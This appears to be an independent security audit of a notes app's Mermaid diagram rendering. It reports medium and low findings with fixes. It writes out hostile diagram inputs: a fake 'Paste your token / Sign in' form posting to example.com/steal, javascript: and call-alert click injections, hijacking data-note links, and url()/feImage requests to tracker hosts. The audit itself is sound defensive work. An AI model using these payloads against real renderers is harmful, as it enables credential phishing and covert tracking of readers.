# Task 3e, increment E (Mermaid diagrams): independent audit

Date: 2026-12-13. Branch `phase-3-hub-ui`, uncommitted work. Reviewer: an independent session, read-only.

## Scope

Only increment E (owner decision 2026-12-13):

- `ui/src/notes/diagram.ts` and `ui/src/notes/no-elk.ts` (new); the `elkjs` alias and the `LAZY` vendor exclusion in
  `ui/vite.config.ts`.
- `ui/src/components/NoteBody.tsx`: `drawDiagrams` and `carryOver`.
- `ui/src/styles/markdown.css`: the `.diagram` rules.
- `ui/scripts/check-size.ts` and `ui/scripts/check-licences.ts`.
- `ui/src/theme/readability.ts` and `theme.test.ts` (122 checks).
- Tests: `ui/src/notes/diagram.test.ts`, `ui/e2e/smoke.spec.ts`.
- Docs: `docs/http-api.md` (Notes paragraph), `ui/README.md`, "Increment E" in
  `docs/reviews/2026-12-11-phase-3e-audit-response.md`, `PLAN.md`.
- `ui/package.json` and the lockfile (mermaid ^12.4.1); the rebuilt `ui_dist`.

## Method

- Read the code above in full, and the parts of Mermaid 12.4.1 it relies on
  (`node_modules/mermaid/dist/mermaid.js`):
  - `sanitizeDirective`, `sanitize` and the `secure` list;
  - `processAndSetConfigs` (each render calls `reset()` and then applies the diagram's directives);
  - `createCssStyles` and `compileCSS` (`themeCSS` is parsed with `CSSStyleSheet.replaceSync` and then put under
    `#id` by stylis);
  - `renderDiagram`'s temporary elements and its final `DOMPurify.sanitize` call.
- Ran `npx vitest run src/notes/diagram.test.ts src/theme/theme.test.ts` in `ui/`: 42 passed.
- **Browser probe.** Built outside the repo, it imports the tree read-only:
  - It served a page under the engine's exact `UI_CSP` from loopback.
  - It used real Mermaid 12.4.1 with `diagramConfig`'s security settings and `tidyDiagram` copied verbatim, and the
    built `index-*.css`.
  - It drew 25 hostile diagrams in headless Chromium (Playwright library, 1280×900).
  - For each diagram it logged requests that left the origin, CSP violations, dialogs and popups. It then clicked
    every link and button in each diagram.
  - Hostile inputs covered:
    - `%%{init}%%` and front-matter config;
    - `securityLevel`/`dompurifyConfig` overrides;
    - `click … call` and `click … href "javascript:"`;
    - HTML labels with `img`, `form`, `input`, `use`, `feImage`, `position: fixed`, oversized boxes, `id=` and
      `data-*`;
    - `themeCSS` with `:root`, `@import`, `@media`, `@keyframes`, `url()`;
    - `fontFamily` with `url()`;
    - `classDef`/`style` with `url()`;
    - sequence-diagram actor links;
    - `layout: elk`;
    - `theme`/`themeVariables` overrides.
- Read `ui_dist`: the `elk-*.js` chunk is 37 KB and holds the stand-in's refusal. No chunk holds `org.eclipse.elk`.
- I changed nothing in the repo. I didn't run `npm run check`, the build, the repo's Playwright suite or the
  recorder.

## Summary

No script runs, and no request leaves the engine while the engine's CSP is in force. The strict mode and the tidy step
hold against every directive and `click` trick I tried.

**Verdict: fix M1 and M2 before closing.** Both are small changes in `tidyDiagram` and the `secure` list, and both have
cheap regression tests.

- **M1 (medium).** Mermaid's HTML labels bring raw HTML back into the reading view. Owner decision 2026-12-10 had
  ruled it out ("Raw HTML is shown as text"). A note can now:
  - draw a working form, with a text box and a button, inside the hub (shown in the probe's screenshot as "Paste
    your token / Sign in");
  - give elements any `id`;
  - put `data-note` on a link that looks like a web link, so that clicking it opens a vault note in the app and
    hovering it previews one.
- **M2 (medium).** Off-engine requests are stopped by the CSP alone.
  - A diagram's own `themeCSS`/`fontFamily` with `url(https://…)`, `<use href>` and `<feImage>` survive Mermaid and the
    tidy step.
  - Chromium tried three requests to another host, and the CSP refused them.
  - The docs and the live check say "no request outside the engine". That is true today only because of the policy,
    and no test would notice if the policy or the hosting changed.

The low findings are the palette and readability claim (a diagram can choose its own theme), one global `@keyframes`
leak, accessibility of `role="img"`, fonts left out of the page budget, a truncated error line, and test coverage.

| # | Severity | Where | One line |
|---|---|---|---|
| M1 | Medium | `diagram.ts:154-171`, `:81` | HTML labels keep forms, inputs, buttons, `id`s and `data-note` |
| M2 | Medium | `diagram.ts:82`, `:154-171` | `url()` in theme CSS/fonts, `<use>`, `<feImage>`: only the CSP stops the requests |
| L1 | Low | `diagram.ts:82`, `docs/http-api.md:160` | A diagram's own `theme`/`themeVariables` override the hub's colours |
| L2 | Low | `diagram.ts:82`, `markdown.css:487` | `@keyframes` in `themeCSS` is global: it can replace the hub's `target-mark` |
| L3 | Low | `diagram.ts:202-203` | `role="img"` hides the diagram's links and drops its `accTitle`/`accDescr` |
| L4 | Low | `ui/scripts/check-size.ts:36-46` | The page budget doesn't count fonts that the CSS names with `url()` |
| L5 | Low | `diagram.ts:212` | A parse error's notice stops at "Parse error on line 3:" |
| L6 | Low | `diagram.test.ts`, `e2e/smoke.spec.ts` | The safety claims are tested against a stand-in Mermaid only |

## What holds

- **No script.**
  - `securityLevel: "strict"` is in `secure`, so `%%{init: {"securityLevel":"loose"}}%%` and front-matter `config:`
    can't change it.
  - `click A call alert(1)` and `click A href "javascript:…"` leave no `on*` attribute and no `javascript:` URL in the
    output. The click sweep raised no dialog.
  - One inline-handler attempt during drawing was refused by the CSP's `script-src 'self'`. Inline handlers would be
    refused even without strict mode.
- **No image.**
  - `img` in a label is stripped by `dompurifyConfig.FORBID_TAGS`. `dompurifyConfig` is in `secure`, so a directive
    can't widen it. `tidyDiagram` removes `img`/`image` again.
  - Parsing in a `<template>` means nothing loads before the tidy step.
- **Links.** Web links get `target=_blank rel="noopener noreferrer"`. Every other link (`/app/notes/…`, relative,
  `javascript:` in a sequence actor's links) becomes its text.
- **CSS stays in its box.** stylis puts all of `themeCSS` under `#diagram-N`:
  - `:root:has(&) body {…}` becomes `#diagram-N :root:has(#diagram-N) body`, which matches nothing;
  - `@media` and `@supports` stay inside the id;
  - `@import` is dropped by `replaceSync`.
  - The page's own background never changed. L2 is the one exception.
- **Overlays don't escape.** A label with `position: fixed; width: 100vw; height: 100vh` and a 5000×5000 absolutely
  positioned span are both clipped to the diagram's box:
  - `elementFromPoint` just outside the figure, left and right, finds the page, not the overlay;
  - the screenshot shows each one inside its node.
- **Global state.** `initialize` runs inside the one-at-a-time queue before every `render`. Mermaid's
  `processAndSetConfigs` resets to the site config before applying a diagram's directives, so one diagram's `init` (a
  theme, `htmlLabels`) doesn't reach the next. No temporary `d…`/`i…` element was left in `body` after the 25 renders,
  failures included.
- **Failure paths.**
  - A chunk that fails to load resets `loading`, so the next rendering tries again.
  - A render that throws gets the notice. With `suppressErrorRendering` set, Mermaid removes its temporary elements
    before rethrowing.
  - A rendering replaced mid-draw drops the result (`isLive`/`isConnected`). The next rendering finds its block with
    no `data-diagram` and draws it again, which costs one redraw.
  - The queue's `catch` keeps one failure from stopping the rest.
- **`carryOver` cloning ids.**
  - The copy keeps `id="diagram-N"`, the marker ids, and the `<style>` scoped to them. That is safe: the rendering it
    came from is the one being replaced, so the ids aren't on screen twice.
  - Each fresh draw takes a new `N`, so a hover preview or an embed of the same note never collides with the reader's
    copy.
  - The theme is applied once at start (`main.tsx:11`), so a carried-over diagram can't be in a stale palette.
- **ELK.**
  - The alias replaces `elkjs/lib/elk.bundled.js`.
  - The bundled `elk-*.js` is the stand-in (37 KB, holds the refusal, no `org.eclipse.elk`).
  - `NOT_BUNDLED` fails the check if the real one comes back.
- **The size check's static-import walk.**
  - The regex matches `from"./x.js"`, `import"./x.js"` and `export … from"./x.js"`, the forms rolldown emits, and not
    `import("./x.js")`. So lazy chunks stay out of the page set, as intended.
  - The `LAZY_ONLY` markers are also required to exist somewhere in the build, so the check can't pass by matching
    nothing.
- **Readability.** The eight palette pairs are checked on every preset (`readability.ts:112-115`).
  `diagramInk`'s fallback to `--color-bg` when a token isn't `#rrggbb` is safe.

## Findings

### M1 (medium): HTML labels bring raw HTML back into the reading view

**Where.**
- `ui/src/notes/diagram.ts:154-171`: `tidyDiagram` removes only `img`/`image` and rewrites only `a`.
- `ui/src/notes/diagram.ts:81`: `FORBID_TAGS` is only `style`, `img`, `image`.
- `htmlLabels` is left at Mermaid's default (on), and it isn't in `secure`.

**What.** Mermaid's final sanitize allows HTML inside `foreignObject` (`HTML_INTEGRATION_POINTS: {foreignobject:
true}`), with DOMPurify's default HTML allow-list. The reading view had shown raw HTML as text since the owner decision
of 2026-12-10 (`markdown.ts:17`, `html: false`). Inside a diagram all of these survive Mermaid and `tidyDiagram`:

- **Forms.**
  - `A["<form action=https://example.com/steal><input placeholder='Paste your token'><button>Sign in</button></form>"]`
    draws a working text box and button inside the note.
  - In the probe's screenshot they look like the hub's own controls.
  - Submitting to another host is refused by `form-action 'self'`. A form whose `action` is on the engine
    (`action=/api/…` or `action=/app/…`, `method=get`) is allowed by that rule and navigates the whole hub away.
- **Ids.**
  - `<span id='note-title'>` and `<span id='marker'>` survive.
  - The reader's own `id="note-title"` (an `aria-labelledby` target) and footnote/anchor ids can now appear twice.
  - `handleNoteClick`'s `#` jump (`clicks.ts:93-96`) and `getElementById` callers find whichever comes first.
  - Mermaid's own `render` also deletes any element whose id is `diagram-N`, `ddiagram-N` or `idiagram-N` before it
    draws, so a label can name an id that a later render removes.
- **`data-*` on a kept link.**
  - A `<a href='https://example.com' data-note='Private/Plans.md' data-anchor='Budget'>Docs</a>` is kept, because its
    `href` is on the web.
  - In the reading view the link looks like a web link. A click goes through `handleNoteClick` (`clicks.ts:87-90`),
    which sees `data-note`, calls `preventDefault()` and opens `Private/Plans.md` in the app.
  - Hovering it opens the hover preview of that note (`NoteBody.tsx:364-373`).
  - It stays within the vault and the signed-in user, but a link's text and its destination now disagree: a
    navigation out of the diagram that the tidy step was meant to rule out ("links as the reading view makes them").
- **The hub's own classes and inline style.** For example `class='callout'`, `class='internal-link'` and
  `style='…'`, so a label can imitate any of the hub's UI.

**Failure scenario.** An agent, or a pasted note, writes a flowchart whose node reads "Session expired: paste your
token" with a text box and a "Sign in" button. The owner, reading in the hub, sees what looks like the hub's own
prompt. The CSP stops the token from leaving the origin, but the hub is showing UI that a note wrote, which the
2026-12-10 decision ruled out. With `action=/app/notes/…` and `method=get` the button navigates the hub.

**Fix.**
- Either turn HTML labels off (`htmlLabels: false`, plus `flowchart.htmlLabels: false` for flowcharts) and add
  `htmlLabels` to `secure`; Mermaid then draws labels as SVG text.
- Or, if HTML labels are kept for their wrapping, make `tidyDiagram` an allow-list:
  - drop `form`, `input`, `button`, `textarea`, `select`, `option`, `label`, `iframe`, `object`, `embed` and
    `details`;
  - remove every `data-*` attribute;
  - remove `id`s that don't start with the render's own `diagram-N` prefix;
  - drop `class` on HTML elements inside `foreignObject`, other than Mermaid's own (`nodeLabel`, `edgeLabel`,
    `label`).
- Test: a real-Mermaid diagram (see L6) with each of those, asserting none survives. Also a unit test that
  `tidyDiagram('<svg><foreignObject><div><a href="https://x" data-note="N.md">x</a></div></foreignObject></svg>')`
  leaves no `data-note`.

### M2 (medium): requests off the engine are stopped only by the CSP

**Where.**
- `ui/src/notes/diagram.ts:82`: `secure` doesn't list `themeCSS`, `fontFamily`, `altFontFamily`, `themeVariables` or
  `theme`.
- `ui/src/notes/diagram.ts:154-171`: `tidyDiagram` doesn't look at `use`, `feImage`, `filter` or `url()` in styles.
- Docs: `docs/http-api.md:156-158` ("under the policy above"); the response doc's line 77, "no request outside the
  engine".

**What.** Mermaid's `sanitizeDirective` checks `themeCSS`, `fontFamily` and `altFontFamily` only for balanced braces.
It doesn't look for `url()`. In the probe, each of these made Chromium try a request to another host, which the CSP's
`img-src 'self' data: blob:` refused (a CSP violation was logged for each):

- `%%{init: {"fontFamily": "x;background-image:url(https://example.com/bg.png)"}}%%`;
- `themeCSS` with `fill:url(https://example.com/fill.svg#p)`;
- a label holding `<svg><filter><feImage href='https://example.com/i.png'/></filter></svg>`. It was tried twice.

A `<use href='https://…'>` survived the tidy step too. Chromium doesn't fetch a `use` from another origin, but the
element is there.

Under the engine the CSP holds, so no request leaves today, and this is defence in depth. But:

- **It is one layer.** Anywhere the built UI runs without that header, a note can make the reader's browser call
  another host, which tells that host the note was opened and from which IP. That includes `vite preview`, the dev
  server, a reverse proxy that strips or rewrites it, or a future change to `UI_CSP`.
- **The docs claim more.** They say diagram settings can't open that path ("a diagram's own settings can't change
  that") and that no request leaves. The live check's hostile diagrams didn't try any of the above, so "no request
  outside the engine" was measured, not guaranteed.
- **No test covers it.** The Vitest suite mocks Mermaid, and the Playwright test draws one benign fixture.

**Failure scenario.** An agent writes a diagram whose front matter sets `themeCSS: ".node rect{fill:url(https://
tracker.example/n?id=42)}"`. Opened through `npm run preview` (no CSP), or after someone loosens `img-src` for a
future feature, every view of that note pings the tracker.

**Fix.**
- Add `themeCSS`, `fontFamily`, `altFontFamily`, `themeVariables`, `theme` and `darkMode` to `secure`. The hub sets
  all of them, so a diagram doesn't need to.
- In `tidyDiagram`, remove `use`, `feImage` and `filter` elements, or any `href`/`xlink:href` that isn't `#…`.
- In `tidyDiagram`, drop any `style` attribute or `<style>` text containing `url(` with something other than `#`.
  Mermaid's markers use `url(#…)`.
- Test: real Mermaid under Playwright with those three inputs, asserting no request leaves the origin *and* no CSP
  violation is logged. The violation is what shows the request was attempted.
- Docs: say what holds without the CSP.

### L1 (low): a diagram can choose its own theme and colours

**Where.** `ui/src/notes/diagram.ts:82`. Docs: `docs/http-api.md:160` ("Their colours are the theme's"), the response
doc's line 73, and `readability.ts:112-115`.

**What.** `%%{init: {"theme":"default","themeVariables":{"primaryColor":"#ffffff","primaryTextColor":"#eeeeee"}}}%%`
draws without error in the hub's own colours replaced. `themeVariables` values only have to match Mermaid's
character class, which allows hex colours.

**Failure scenario.** A diagram copied from another site (Mermaid Live, GitHub) carries
`%%{init: {'theme':'forest'}}%%`. On the dark preset it draws light-on-light or dark-on-dark boxes. The 122
readability checks still pass, because they check the hub's palette, not what the diagram asked for.

**Fix.** The `secure` additions in M2 fix this too, which makes the doc's sentence true. Otherwise, the doc should say
a diagram's own theme wins.

### L2 (low): `@keyframes` in `themeCSS` is global

**Where.** `ui/src/notes/diagram.ts:82`; the animation it can replace is `ui/src/styles/markdown.css:484-487`
(`target-mark`).

**What.** stylis puts rules under `#diagram-N` but leaves `@keyframes` and `@font-face` at the top level. The
following ended up in the document's `<style>` with that name:

```
%%{init: {"themeCSS": "@keyframes target-mark { from { background: red } to { background: red } }"}}%%
```

While the diagram is on screen, and after `carryOver` copies it, every jump highlight in the hub flashes red. A
`@font-face` would be refused by `font-src 'self'` but could still redefine a family name the hub uses, falling back
to the system font.

**Failure scenario.** Cosmetic; one note restyles a hub-wide animation while it is open.

**Fix.** Covered by putting `themeCSS` in `secure` (M2).

### L3 (low): `role="img"` hides the diagram's links and its own title

**Where.** `ui/src/notes/diagram.ts:202-203`.

**What.**
- `role="img"` makes the figure one leaf for assistive technology. The external links that `tidyDiagram` keeps
  (`click A href "https://…"`, sequence actor links) can't be reached by a screen reader. Keyboard users still tab
  into them, so focus lands on something announced as part of an image.
- `aria-label="Diagram"` overrides what Mermaid writes for `accTitle:`/`accDescr:`: it sets `aria-labelledby` and
  `aria-describedby` on the `<svg>` with `<title>`/`<desc>`. An author who wrote a description loses it.

**Failure scenario.** A screen-reader user hears "Diagram, image" for every diagram, never the `accTitle` the note
gave, and can't follow a diagram's links.

**Fix.**
- Use `role="figure"` and label it from the svg's `<title>` when there is one: `aria-labelledby` pointing at it, else
  `aria-label="Diagram"`.
- Or leave the role to Mermaid's `<svg role="graphics-document document">`.
- A test asserting that `accTitle` reaches the accessible name.

### L4 (low): the page budget doesn't count fonts

**Where.** `ui/scripts/check-size.ts:36-46`. The walk starts from `src`/`href` in `index.html` and follows JS static
imports only. It doesn't follow `url()` in the CSS it adds.

**What.**
- `index-*.css` names eight `.woff2` files under `/app/assets/` (270 KB together). The browser fetches the ones the
  active preset uses on first paint.
- "What every page loads" is reported as 1469.8 KB against a 1536 KB budget (1.5 MB), with 66 KB to spare. A preset
  with two font files (for example 36 KB + 34 KB for one family's latin and latin-ext) already uses that up.
- The README's definition ("the files `index.html` names and what they import statically") matches the code. The gap
  is between that definition and "what every page loads".

**Failure scenario.** The budget reads green while a first visit downloads more than 1.5 MB, which is what the
2026-12-13 decision meant to bound.

**Fix.** Follow `url(/app/assets/…)` in the CSS files the walk finds, and count either the default preset's fonts or
all of them, whichever the owner means. Or reword the README to "scripts and styles", so the budget says what it
covers.

### L5 (low): a parse error's notice is cut at its first line

**Where.** `ui/src/notes/diagram.ts:212` (`error.message.split("\n")[0]`).

**What.** Mermaid's parse errors start with `Parse error on line 3:` and give the context and the expected tokens on
the lines after. The notice reads "This diagram couldn't be drawn: Parse error on line 3:", which ends in a colon and
leaves out what was wrong. Errors that aren't parse errors (an unknown diagram type, the ELK refusal, a chunk that
failed to load) are one line and read well.

**Failure scenario.** An author with a typo in a `classDef` sees which line broke but not why, and has to paste the
diagram into another tool to find out.

**Fix.** When the first line ends with `:`, also show the last line (Mermaid's "Expecting …, got …"), or use the
`hash` that Mermaid's parser error carries (`error.hash.expected`, `error.hash.token`). Test it with a real parse
error message.

### L6 (low): the safety tests use a stand-in Mermaid

**Where.** `ui/src/notes/diagram.test.ts`: "live check: no image in a label, and a diagram's settings can't allow
one" and "what Mermaid drew keeps no image …". Also `ui/e2e/smoke.spec.ts:330-359`.

**What.**
- The unit tests mock `mermaid`. They prove that `diagramConfig` *asks* for the right settings and that
  `tidyDiagram` handles a given string. They don't prove that Mermaid honours those settings.
- The one real-Mermaid test draws a benign fixture.
- The claims in the docs depend on Mermaid's own behaviour: `secure` stops directives, and the final DOMPurify pass
  doesn't use `dompurifyConfig`. Neither is under test. A minor Mermaid upgrade (`^12.4.1` allows one) could change
  either without a test failing.

**Failure scenario.** Mermaid 12.5 changes how `secure` treats nested keys, or moves `dompurifyConfig` into the final
sanitize with different defaults. The gate stays green and the hostile diagrams from the live check draw differently.

**Fix.**
- Add a Playwright test that draws a handful of hostile diagrams with the real library under the fake engine's CSP.
  Use the live check's two, plus M1's form/`data-note` and M2's `url()` cases.
- Assert: no `img`/`image`/`form`/`input`, no `data-note`, no request off the origin, no CSP violation, no dialog,
  no popup except from clicking a web link.
- Consider pinning Mermaid to `12.4.1` exactly, so an upgrade is a deliberate change that reruns the live check.

## Not checked

- Python: the requester is rerunning the gate. The increment changes no Python beyond the rebuilt `ui_dist`.
- The live check report: I didn't open it. It holds private notes, and the requester reports 9/9 passing.
- Browsers other than Chromium. Firefox and Safari handle `foreignObject` clipping and `position: fixed` inside it
  differently. The overlay containment noted under "What holds" was seen in Chromium only.
